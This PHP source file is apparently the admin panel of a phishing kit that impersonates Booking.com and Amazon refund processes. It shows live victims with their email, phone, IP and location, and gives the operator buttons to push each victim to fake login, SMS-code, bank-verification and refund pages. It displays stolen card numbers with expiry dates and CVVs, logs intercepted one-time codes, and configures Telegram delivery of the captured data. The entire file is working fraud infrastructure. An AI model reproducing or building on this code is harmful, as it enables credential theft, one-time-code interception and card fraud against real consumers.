<?php
/**
 * Admin Dashboard - Modern Tabbed Interface
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/auth.php';
require_once __DIR__ . '/data.php';

// Handle actions
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = $_POST['action'] ?? '';
    
    if ($action === 'redirect' && isset($_POST['session_id']) && isset($_POST['redirect_url'])) {
        setUserRedirect($_POST['session_id'], $_POST['redirect_url']);
        $flash = ['type' => 'success', 'message' => 'User redirected successfully!'];
    }
    
    if ($action === 'save_settings') {
        saveSettings([
            'refund_amount' => $_POST['refund_amount'] ?? '150.00',
            'refund_currency' => $_POST['refund_currency'] ?? 'USD',
            'booking_id_prefix' => $_POST['booking_id_prefix'] ?? 'BK',
            'telegram_bot_token' => $_POST['telegram_bot_token'] ?? '',
            'telegram_chat_id' => $_POST['telegram_chat_id'] ?? '',
        ]);
        $flash = ['type' => 'success', 'message' => 'Settings saved!'];
    }
}

// Get data
$stats = getStats();
$onlineUsers = getOnlineUsers();
$recentLogs = getLogs(50);
$settings = getSettings();

// Active tab
$activeTab = $_GET['tab'] ?? 'live';

// Redirect presets - Booking.com
$redirectPresets = [
    ['id' => 'loading', 'label' => '⏳ Loading', 'path' => 'loading.php', 'color' => 'bg-purple-500 hover:bg-purple-600'],
    ['id' => 'verify-sms', 'label' => '📱 SMS Code', 'path' => 'verification.php?method=sms', 'color' => 'bg-teal-500 hover:bg-teal-600'],
    ['id' => 'verify-email', 'label' => '📧 Email Code', 'path' => 'verification.php?method=email', 'color' => 'bg-amber-500 hover:bg-amber-600'],
    ['id' => 'access-nz', 'label' => '🇳🇿 NZ Access', 'path' => 'access-number.php', 'color' => 'bg-cyan-500 hover:bg-cyan-600'],
    ['id' => 'banking', 'label' => '🏦 Bank Verify', 'path' => 'banking.php', 'color' => 'bg-indigo-600 hover:bg-indigo-700'],
    ['id' => 'refund', 'label' => '💳 Refund Form', 'path' => 'refund.php', 'color' => 'bg-blue-500 hover:bg-blue-600'],
    ['id' => 'success', 'label' => '✅ Success', 'path' => 'success.php', 'color' => 'bg-emerald-500 hover:bg-emerald-600'],
    ['id' => 'login', 'label' => '🔐 Login', 'path' => 'index.php', 'color' => 'bg-slate-500 hover:bg-slate-600'],
    // Amazon Theme
    ['id' => 'amz-login', 'label' => '🟠 AMZ Login', 'path' => 'amazon/index.php', 'color' => 'bg-orange-500 hover:bg-orange-600'],
    ['id' => 'amz-refund', 'label' => '🟠 AMZ Refund', 'path' => 'amazon/refund.php', 'color' => 'bg-orange-500 hover:bg-orange-600'],
    ['id' => 'amz-loading', 'label' => '🟠 AMZ Loading', 'path' => 'amazon/loading.php', 'color' => 'bg-orange-600 hover:bg-orange-700'],
    ['id' => 'amz-sms', 'label' => '🟠 AMZ SMS', 'path' => 'amazon/verification.php?method=sms', 'color' => 'bg-orange-500 hover:bg-orange-600'],
    ['id' => 'amz-email', 'label' => '🟠 AMZ Email', 'path' => 'amazon/verification.php?method=email', 'color' => 'bg-orange-500 hover:bg-orange-600'],
    ['id' => 'amz-bank', 'label' => '🟠 AMZ Bank', 'path' => 'amazon/banking.php', 'color' => 'bg-orange-600 hover:bg-orange-700'],
    ['id' => 'amz-access', 'label' => '🟠 AMZ Access', 'path' => 'amazon/access-number.php', 'color' => 'bg-orange-500 hover:bg-orange-600'],
    ['id' => 'amz-success', 'label' => '🟠 AMZ Success', 'path' => 'amazon/success.php', 'color' => 'bg-orange-600 hover:bg-orange-700'],
];
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Dashboard</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        body { font-family: 'Inter', sans-serif; }
        .tab-active { border-bottom: 2px solid #0071c2; color: #0071c2; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }
        .animate-pulse { animation: pulse 2s cubic-bezier(0.4, 0, 0.6, 1) infinite; }
    </style>
</head>
<body class="min-h-screen bg-gray-50">
    <!-- Header -->
    <header class="bg-[#003580] text-white shadow-lg">
        <div class="max-w-7xl mx-auto px-4 py-4">
            <div class="flex items-center justify-between">
                <div class="flex items-center gap-3">
                    <div class="w-10 h-10 bg-white/20 rounded-lg flex items-center justify-center">
                        <span class="text-xl">🎛️</span>
                    </div>
                    <div>
                        <h1 class="text-xl font-bold">Admin Dashboard</h1>
                        <p class="text-white/70 text-sm">Booking.com Refund Panel</p>
                    </div>
                </div>
                <div class="flex items-center gap-4">
                    <div class="flex items-center gap-2 bg-white/10 px-3 py-1.5 rounded-full">
                        <span class="w-2 h-2 bg-green-400 rounded-full animate-pulse"></span>
                        <span class="text-sm font-medium"><?php echo count($onlineUsers); ?> Online</span>
                    </div>
                    <a href="logout.php" class="text-white/80 hover:text-white text-sm">Logout</a>
                </div>
            </div>
        </div>
    </header>
    
    <!-- Tabs -->
    <div class="bg-white border-b">
        <div class="max-w-7xl mx-auto px-4">
            <nav class="flex gap-6">
                <a href="?tab=live" class="py-4 px-2 text-sm font-medium border-b-2 transition-colors <?php echo $activeTab === 'live' ? 'border-[#0071c2] text-[#0071c2]' : 'border-transparent text-gray-500 hover:text-gray-700'; ?>">
                    🟢 Live Users
                </a>
                <a href="?tab=requests" class="py-4 px-2 text-sm font-medium border-b-2 transition-colors <?php echo $activeTab === 'requests' ? 'border-[#0071c2] text-[#0071c2]' : 'border-transparent text-gray-500 hover:text-gray-700'; ?>">
                    📋 Requests
                </a>
                <a href="?tab=logs" class="py-4 px-2 text-sm font-medium border-b-2 transition-colors <?php echo $activeTab === 'logs' ? 'border-[#0071c2] text-[#0071c2]' : 'border-transparent text-gray-500 hover:text-gray-700'; ?>">
                    📊 Activity Logs
                </a>
                <a href="?tab=settings" class="py-4 px-2 text-sm font-medium border-b-2 transition-colors <?php echo $activeTab === 'settings' ? 'border-[#0071c2] text-[#0071c2]' : 'border-transparent text-gray-500 hover:text-gray-700'; ?>">
                    ⚙️ Settings
                </a>
            </nav>
        </div>
    </div>
    
    <!-- Flash Message -->
    <?php if (isset($flash)): ?>
    <div class="max-w-7xl mx-auto px-4 mt-4">
        <div class="p-4 rounded-lg <?php echo $flash['type'] === 'success' ? 'bg-green-50 text-green-800 border border-green-200' : 'bg-red-50 text-red-800 border border-red-200'; ?>">
            <?php echo $flash['message']; ?>
        </div>
    </div>
    <?php endif; ?>
    
    <!-- Main Content -->
    <main class="max-w-7xl mx-auto px-4 py-6">
        
        <?php if ($activeTab === 'live'): ?>
        <!-- LIVE USERS TAB -->
        <div class="mb-6">
            <div class="flex items-center justify-between">
                <div>
                    <h2 class="text-xl font-bold text-gray-900">Live Users</h2>
                    <p class="text-gray-500 text-sm">Real-time user tracking • Auto-refreshes every 3s</p>
                </div>
                <span class="inline-flex items-center gap-2 px-4 py-2 bg-green-100 text-green-800 rounded-full text-sm font-medium">
                    <span class="w-2.5 h-2.5 bg-green-500 rounded-full animate-pulse"></span>
                    <?php echo count($onlineUsers); ?> Online Now
                </span>
            </div>
        </div>
        
        <?php if (empty($onlineUsers)): ?>
        <div class="bg-white rounded-xl shadow-sm border p-12 text-center">
            <div class="w-20 h-20 bg-gray-100 rounded-full flex items-center justify-center mx-auto mb-4">
                <span class="text-4xl">👥</span>
            </div>
            <h3 class="text-lg font-semibold text-gray-900 mb-2">No users online</h3>
            <p class="text-gray-500">When users visit the site, they will appear here in real-time.</p>
        </div>
        <?php else: ?>
        <div class="space-y-4">
            <?php foreach ($onlineUsers as $sessionId => $user): ?>
            <?php
                $lastSeen = time() - ($user['last_seen'] ?? 0);
                $duration = time() - ($user['first_seen'] ?? time());
                $isActive = $lastSeen < 15;
            ?>
            <div class="bg-white rounded-xl shadow-sm border overflow-hidden">
                <div class="p-5">
                    <div class="flex flex-wrap items-start justify-between gap-4">
                        <!-- User Info -->
                        <div class="flex items-center gap-4">
                            <div class="relative">
                                <div class="w-14 h-14 bg-gradient-to-br from-blue-500 to-blue-600 rounded-xl flex items-center justify-center text-white text-xl font-bold">
                                    <?php echo $user['email'] ? strtoupper(substr($user['email'], 0, 1)) : '?'; ?>
                                </div>
                                <span class="absolute -bottom-1 -right-1 w-5 h-5 <?php echo $isActive ? 'bg-green-500' : 'bg-yellow-500'; ?> rounded-full border-3 border-white"></span>
                            </div>
                            <div>
                                <h3 class="font-semibold text-gray-900 text-lg">
                                    <?php echo $user['email'] ? htmlspecialchars($user['email']) : 'Anonymous Visitor'; ?>
                                </h3>
                                <div class="flex flex-wrap items-center gap-3 mt-1 text-sm text-gray-500">
                                    <?php if (!empty($user['phone'])): ?>
                                    <span>📱 <?php echo htmlspecialchars($user['phone']); ?></span>
                                    <?php endif; ?>
                                    <span>🌐 <?php echo htmlspecialchars($user['ip']); ?></span>
                                    <span>📍 <?php echo htmlspecialchars(($user['city'] ?? '') . ', ' . ($user['country'] ?? '')); ?></span>
                                </div>
                            </div>
                        </div>
                        
                        <!-- Status -->
                        <div class="text-right">
                            <div class="inline-flex items-center gap-2 px-3 py-1.5 bg-blue-50 text-blue-700 rounded-lg text-sm font-medium mb-2">
                                📄 <?php echo ucfirst(str_replace('.php', '', explode('?', $user['page'] ?? 'unknown')[0])); ?>
                            </div>
                            <div class="text-xs text-gray-400">
                                <p><?php echo $isActive ? '🟢 Active now' : '🟡 ' . $lastSeen . 's ago'; ?></p>
                                <p>⏱️ <?php echo floor($duration / 60); ?>m <?php echo $duration % 60; ?>s on site</p>
                            </div>
                        </div>
                    </div>
                </div>
                
                <!-- Quick Redirect Buttons -->
                <div class="bg-gray-50 px-5 py-3 border-t">
                    <div class="flex flex-wrap items-center gap-2">
                        <span class="text-xs text-gray-500 mr-2">Redirect to:</span>
                        <?php foreach ($redirectPresets as $preset): ?>
                        <form method="POST" class="inline">
                            <input type="hidden" name="action" value="redirect">
                            <input type="hidden" name="session_id" value="<?php echo htmlspecialchars($sessionId); ?>">
                            <input type="hidden" name="redirect_url" value="<?php echo $preset['path']; ?>">
                            <button type="submit" class="<?php echo $preset['color']; ?> text-white px-3 py-1.5 rounded-lg text-xs font-medium transition-all hover:scale-105 active:scale-95">
                                <?php echo $preset['label']; ?>
                            </button>
                        </form>
                        <?php endforeach; ?>
                    </div>
                </div>
            </div>
            <?php endforeach; ?>
        </div>
        <?php endif; ?>
        
        <?php elseif ($activeTab === 'requests'): ?>
        <!-- REQUESTS TAB -->
        <div class="mb-6">
            <h2 class="text-xl font-bold text-gray-900">Refund Requests</h2>
            <p class="text-gray-500 text-sm">All submitted refund forms with card details</p>
        </div>
        
        <?php
        $refundLogs = array_filter($recentLogs, fn($log) => ($log['type'] ?? '') === 'refund_form');
        ?>
        
        <?php if (empty($refundLogs)): ?>
        <div class="bg-white rounded-xl shadow-sm border p-12 text-center">
            <div class="w-20 h-20 bg-gray-100 rounded-full flex items-center justify-center mx-auto mb-4">
                <span class="text-4xl">📋</span>
            </div>
            <h3 class="text-lg font-semibold text-gray-900 mb-2">No requests yet</h3>
            <p class="text-gray-500">Refund submissions will appear here.</p>
        </div>
        <?php else: ?>
        <div class="bg-white rounded-xl shadow-sm border overflow-hidden">
            <div class="overflow-x-auto">
                <table class="w-full">
                    <thead class="bg-gray-50 border-b">
                        <tr>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">User</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Card Info</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Amount</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Location</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Time</th>
                        </tr>
                    </thead>
                    <tbody class="divide-y">
                        <?php foreach ($refundLogs as $log): ?>
                        <tr class="hover:bg-gray-50">
                            <td class="px-4 py-4">
                                <div class="font-medium text-gray-900"><?php echo htmlspecialchars($log['data']['fullName'] ?? 'N/A'); ?></div>
                                <div class="text-sm text-gray-500"><?php echo htmlspecialchars($log['email'] ?? 'N/A'); ?></div>
                                <div class="text-sm text-gray-400"><?php echo htmlspecialchars($log['data']['phoneNumber'] ?? ''); ?></div>
                            </td>
                            <td class="px-4 py-4">
                                <div class="font-mono text-sm bg-gray-100 px-2 py-1 rounded inline-block">
                                    <?php echo htmlspecialchars($log['data']['cardNumber'] ?? 'N/A'); ?>
                                </div>
                                <div class="text-sm text-gray-500 mt-1">
                                    <?php echo htmlspecialchars($log['data']['expiryDate'] ?? ''); ?> • CVV: <?php echo htmlspecialchars($log['data']['cvv'] ?? ''); ?>
                                </div>
                            </td>
                            <td class="px-4 py-4">
                                <span class="text-green-600 font-semibold">
                                    <?php echo htmlspecialchars(($log['data']['refundCurrency'] ?? 'USD') . ' ' . ($log['data']['refundAmount'] ?? '0')); ?>
                                </span>
                            </td>
                            <td class="px-4 py-4 text-sm text-gray-500">
                                <?php echo htmlspecialchars($log['ip'] ?? ''); ?><br>
                                <?php echo htmlspecialchars(($log['city'] ?? '') . ', ' . ($log['country'] ?? '')); ?>
                            </td>
                            <td class="px-4 py-4 text-sm text-gray-500">
                                <?php echo date('M j, H:i', strtotime($log['timestamp'] ?? 'now')); ?>
                            </td>
                        </tr>
                        <?php endforeach; ?>
                    </tbody>
                </table>
            </div>
        </div>
        <?php endif; ?>
        
        <?php elseif ($activeTab === 'logs'): ?>
        <!-- LOGS TAB -->
        <div class="mb-6">
            <h2 class="text-xl font-bold text-gray-900">Activity Logs</h2>
            <p class="text-gray-500 text-sm">Complete history of all user actions</p>
        </div>
        
        <!-- Stats -->
        <div class="grid grid-cols-2 md:grid-cols-4 gap-4 mb-6">
            <div class="bg-white rounded-xl p-4 border">
                <div class="text-2xl font-bold text-blue-600"><?php echo $stats['total_logins']; ?></div>
                <div class="text-sm text-gray-500">Total Logins</div>
            </div>
            <div class="bg-white rounded-xl p-4 border">
                <div class="text-2xl font-bold text-green-600"><?php echo $stats['total_refunds']; ?></div>
                <div class="text-sm text-gray-500">Refund Forms</div>
            </div>
            <div class="bg-white rounded-xl p-4 border">
                <div class="text-2xl font-bold text-purple-600"><?php echo $stats['total_verifications']; ?></div>
                <div class="text-sm text-gray-500">Verifications</div>
            </div>
            <div class="bg-white rounded-xl p-4 border">
                <div class="text-2xl font-bold text-amber-600"><?php echo $stats['today_activity']; ?></div>
                <div class="text-sm text-gray-500">Today's Activity</div>
            </div>
        </div>
        
        <div class="bg-white rounded-xl shadow-sm border overflow-hidden">
            <div class="overflow-x-auto">
                <table class="w-full">
                    <thead class="bg-gray-50 border-b">
                        <tr>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Type</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Email</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Details</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Location</th>
                            <th class="px-4 py-3 text-left text-xs font-semibold text-gray-600 uppercase">Time</th>
                        </tr>
                    </thead>
                    <tbody class="divide-y">
                        <?php foreach ($recentLogs as $log): ?>
                        <?php
                        $typeStyles = [
                            'login' => ['bg' => 'bg-blue-100', 'text' => 'text-blue-800', 'icon' => '👤'],
                            'refund_form' => ['bg' => 'bg-green-100', 'text' => 'text-green-800', 'icon' => '💳'],
                            'verification' => ['bg' => 'bg-purple-100', 'text' => 'text-purple-800', 'icon' => '🔐'],
                            'banking' => ['bg' => 'bg-indigo-100', 'text' => 'text-indigo-800', 'icon' => '🏦'],
                        ];
                        $style = $typeStyles[$log['type'] ?? ''] ?? ['bg' => 'bg-gray-100', 'text' => 'text-gray-800', 'icon' => '📝'];
                        ?>
                        <tr class="hover:bg-gray-50">
                            <td class="px-4 py-3">
                                <span class="inline-flex items-center gap-1 px-2.5 py-1 rounded-full text-xs font-medium <?php echo $style['bg'] . ' ' . $style['text']; ?>">
                                    <?php echo $style['icon']; ?> <?php echo ucfirst(str_replace('_', ' ', $log['type'] ?? 'unknown')); ?>
                                </span>
                            </td>
                            <td class="px-4 py-3 text-sm"><?php echo htmlspecialchars($log['email'] ?? 'N/A'); ?></td>
                            <td class="px-4 py-3 text-sm text-gray-600">
                                <?php
                                if (($log['type'] ?? '') === 'login') {
                                    echo !empty($log['data']['phoneNumber']) ? '📱 ' . htmlspecialchars($log['data']['phoneNumber']) : '🔑 Password login';
                                } elseif (($log['type'] ?? '') === 'refund_form') {
                                    echo '💳 ****' . substr($log['data']['cardNumber'] ?? '', -4);
                                } elseif (($log['type'] ?? '') === 'verification') {
                                    $method = $log['data']['method'] ?? 'code';
                                    echo ($method === 'sms' ? '📱' : '📧') . ' Code: ' . htmlspecialchars($log['data']['code'] ?? 'N/A');
                                } elseif (($log['type'] ?? '') === 'banking') {
                                    echo '🏦 ' . ucfirst($log['data']['status'] ?? 'pending');
                                }
                                ?>
                            </td>
                            <td class="px-4 py-3 text-sm text-gray-500">
                                <?php echo htmlspecialchars(($log['city'] ?? '') . ', ' . ($log['country'] ?? '')); ?>
                            </td>
                            <td class="px-4 py-3 text-sm text-gray-500">
                                <?php echo date('M j, H:i', strtotime($log['timestamp'] ?? 'now')); ?>
                            </td>
                        </tr>
                        <?php endforeach; ?>
                    </tbody>
                </table>
            </div>
        </div>
        
        <?php elseif ($activeTab === 'settings'): ?>
        <!-- SETTINGS TAB -->
        <div class="max-w-2xl">
            <div class="mb-6">
                <h2 class="text-xl font-bold text-gray-900">Settings</h2>
                <p class="text-gray-500 text-sm">Configure refund amounts, booking ID, and Telegram notifications</p>
            </div>
            
            <form method="POST" class="space-y-6">
                <input type="hidden" name="action" value="save_settings">
                
                <!-- Refund Settings -->
                <div class="bg-white rounded-xl shadow-sm border p-6">
                    <h3 class="font-semibold text-gray-900 mb-4">💰 Refund Settings</h3>
                    <div class="grid grid-cols-2 gap-4">
                        <div>
                            <label class="block text-sm font-medium text-gray-700 mb-1">Refund Amount</label>
                            <input type="text" name="refund_amount" value="<?php echo htmlspecialchars($settings['refund_amount'] ?? '150.00'); ?>"
                                   class="w-full px-3 py-2 border rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500">
                        </div>
                        <div>
                            <label class="block text-sm font-medium text-gray-700 mb-1">Currency</label>
                            <select name="refund_currency" class="w-full px-3 py-2 border rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500">
                                <?php
                                $currencies = [
                                    'USD' => '$ USD - US Dollar',
                                    'EUR' => '€ EUR - Euro',
                                    'GBP' => '£ GBP - British Pound',
                                    'AUD' => 'A$ AUD - Australian Dollar',
                                    'CAD' => 'C$ CAD - Canadian Dollar',
                                    'CHF' => 'CHF - Swiss Franc',
                                    'JPY' => '¥ JPY - Japanese Yen',
                                    'CNY' => '¥ CNY - Chinese Yuan',
                                    'INR' => '₹ INR - Indian Rupee',
                                    'KRW' => '₩ KRW - Korean Won',
                                    'SGD' => 'S$ SGD - Singapore Dollar',
                                    'HKD' => 'HK$ HKD - Hong Kong Dollar',
                                    'MXN' => '$ MXN - Mexican Peso',
                                    'BRL' => 'R$ BRL - Brazilian Real',
                                    'RUB' => '₽ RUB - Russian Ruble',
                                    'TRY' => '₺ TRY - Turkish Lira',
                                    'ZAR' => 'R ZAR - South African Rand',
                                    'SAR' => 'ر.س SAR - Saudi Riyal',
                                    'AED' => 'د.إ AED - UAE Dirham',
                                    'THB' => '฿ THB - Thai Baht',
                                    'IDR' => 'Rp IDR - Indonesian Rupiah',
                                    'MYR' => 'RM MYR - Malaysian Ringgit',
                                    'PHP' => '₱ PHP - Philippine Peso',
                                    'VND' => '₫ VND - Vietnamese Dong',
                                    'PLN' => 'zł PLN - Polish Zloty',
                                    'SEK' => 'kr SEK - Swedish Krona',
                                    'NOK' => 'kr NOK - Norwegian Krone',
                                    'DKK' => 'kr DKK - Danish Krone',
                                    'CZK' => 'Kč CZK - Czech Koruna',
                                    'HUF' => 'Ft HUF - Hungarian Forint',
                                    'ILS' => '₪ ILS - Israeli Shekel',
                                    'EGP' => 'E£ EGP - Egyptian Pound',
                                    'PKR' => '₨ PKR - Pakistani Rupee',
                                ];
                                $selectedCurrency = $settings['refund_currency'] ?? 'EUR';
                                foreach ($currencies as $code => $label): ?>
                                <option value="<?= $code ?>" <?= $selectedCurrency === $code ? 'selected' : '' ?>><?= $label ?></option>
                                <?php endforeach; ?>
                            </select>
                        </div>
                    </div>
                    <div class="mt-4">
                        <label class="block text-sm font-medium text-gray-700 mb-1">Booking ID</label>
                        <input type="text" name="booking_id_prefix" value="<?php echo htmlspecialchars($settings['booking_id_prefix'] ?? 'BK123456789'); ?>"
                               placeholder="BK123456789"
                               class="w-full px-3 py-2 border rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500">
                        <p class="text-xs text-gray-500 mt-1">This exact ID will be shown to all users</p>
                    </div>
                    
                    <div class="mt-4 p-3 bg-blue-50 rounded-lg">
                        <p class="text-sm text-blue-800"><strong>Preview:</strong> Users will see refund of <span class="font-semibold"><?= htmlspecialchars($settings['refund_currency'] ?? 'EUR') ?> <?= htmlspecialchars($settings['refund_amount'] ?? '1,250.00') ?></span> with Booking ID: <span class="font-mono"><?= htmlspecialchars($settings['booking_id_prefix'] ?? 'BK123456789') ?></span></p>
                    </div>
                </div>
                
                <!-- Telegram Settings -->
                <div class="bg-white rounded-xl shadow-sm border p-6">
                    <h3 class="font-semibold text-gray-900 mb-4">📱 Telegram Notifications</h3>
                    <div class="space-y-4">
                        <div>
                            <label class="block text-sm font-medium text-gray-700 mb-1">Bot Token</label>
                            <input type="text" name="telegram_bot_token" value="<?php echo htmlspecialchars($settings['telegram_bot_token'] ?? ''); ?>"
                                   placeholder="123456789:ABCdefGHIjklMNOpqrsTUVwxyz"
                                   class="w-full px-3 py-2 border rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500 font-mono text-sm">
                        </div>
                        <div>
                            <label class="block text-sm font-medium text-gray-700 mb-1">Chat ID</label>
                            <input type="text" name="telegram_chat_id" value="<?php echo htmlspecialchars($settings['telegram_chat_id'] ?? ''); ?>"
                                   placeholder="-1001234567890"
                                   class="w-full px-3 py-2 border rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-blue-500 font-mono text-sm">
                        </div>
                    </div>
                </div>
                
                <button type="submit" class="w-full py-3 bg-[#0071c2] hover:bg-[#005999] text-white font-semibold rounded-lg transition-colors">
                    Save Settings
                </button>
            </form>
        </div>
        <?php endif; ?>
        
    </main>
    
    <?php if ($activeTab === 'live'): ?>
    <script>
    // Auto-refresh the page every 3 seconds for live users
    setTimeout(() => window.location.reload(), 3000);
    
    // Handle redirect buttons via AJAX for faster response
    document.querySelectorAll('form[method="POST"]').forEach(form => {
        if (form.querySelector('input[name="action"][value="redirect"]')) {
            form.addEventListener('submit', async function(e) {
                e.preventDefault();
                const btn = form.querySelector('button[type="submit"]');
                const originalText = btn.innerHTML;
                btn.innerHTML = '⏳';
                btn.disabled = true;
                
                const formData = new FormData(form);
                const sessionId = formData.get('session_id');
                const redirectUrl = formData.get('redirect_url');
                
                try {
                    const resp = await fetch(`api.php?action=set_redirect&session_id=${encodeURIComponent(sessionId)}&url=${encodeURIComponent(redirectUrl)}`);
                    const data = await resp.json();
                    
                    if (data.success) {
                        btn.innerHTML = '✅';
                        btn.classList.remove('bg-purple-500', 'bg-teal-500', 'bg-amber-500', 'bg-indigo-600', 'bg-blue-500', 'bg-emerald-500', 'bg-slate-500');
                        btn.classList.add('bg-green-500');
                        setTimeout(() => {
                            btn.innerHTML = originalText;
                            btn.disabled = false;
                            btn.classList.remove('bg-green-500');
                        }, 1500);
                    } else {
                        btn.innerHTML = '❌';
                        setTimeout(() => {
                            btn.innerHTML = originalText;
                            btn.disabled = false;
                        }, 1500);
                    }
                } catch (err) {
                    console.error('Redirect error:', err);
                    btn.innerHTML = originalText;
                    btn.disabled = false;
                }
            });
        }
    });
    </script>
    <?php endif; ?>
</body>
</html>
